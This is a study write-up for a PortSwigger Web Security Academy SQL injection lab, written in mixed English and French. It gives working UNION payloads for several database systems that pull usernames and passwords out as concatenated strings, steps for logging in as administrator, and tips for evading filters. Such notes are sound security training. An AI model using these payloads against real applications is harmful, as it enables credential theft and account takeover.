---
description: >-
  Union Attack Extract Multiple Values Into a Single Column notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Union Attack Extract Multiple Values Into a Single Column

### SQL Injection UNION Attack, Retrieving Multiple Values in a Single Column

{% embed url="https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-multiple-values-in-single-column" %}

**Objective:** recover `username` and `password` concatenated in a single column and then authenticate in `administrator`.

#### (1) Quick Prerequisites

* Know the **number of columns** returned by the query (see `ORDER BY` / `UNION NULL` tests).
* Identify which output column(s) are returned in the response (visible constants).

#### 2) Payloads Exemples (selon DBMS)

> Adjust the number of columns (`NULL`/constant) to match the vulnerable query.

* **Oracle / PostgreSQL (concat by `||`) — typical request 2 columns:**

```sql
' UNION SELECT NULL, username||':'||password FROM users-- -
```

* **MySQL (CONCAT) — 2 colonnes :**

```sql
' UNION SELECT NULL, CONCAT(username, ':', password) FROM users-- -
```

* **MSSQL (CONCAT ou +) — 2 colonnes :**

```sql
' UNION SELECT NULL, CONCAT(username, ':', password) FROM users-- -
```

ou

```sql
' UNION SELECT NULL, username + ':' + password FROM users-- -
```

* **If the original request has 3 columns (e.g.):**

{% code overflow="wrap" %}
```sql
' UNION SELECT NULL, NULL, username||':'||password FROM users-- -    -- Oracle/Postgres
```
{% endcode %}

* **Si types incompatibles** (erreur UNION) : forcer conversion / cast :
  * PostgreSQL: `username::text`
  * MySQL: `CAST(username AS CHAR)`
  * Oracle: `TO_CHAR(username)`

#### 3) Concise Procedure

1. Determines `N` columns (`ORDER BY 1..N`).
2. Confirm `UNION SELECT` with `NULL`/constants.
3. Injects the concatenation payload adapted to the GBS and the number of columns.
4. Finds in the answer the `username:password` lines.
5. Identifies `administrator:…` input and uses these credentials to connect to the authentication page.

#### 4) Remarques Pratiques

* If passwords are minced (e.g. bcrypt), direct use for login will fail — you will then need to use a password if allowed or confirm that passwords are clear (high security incident).
* If the application only displays one column, concatenation is the right approach; if it renders several columns, prefer `UNION SELECT username, password` for clarity.
* If `UNION` is filtered, try variations in spacing/comments or functions (`CONCAT`, `CHR`/`CHAR`) to bypass filters.
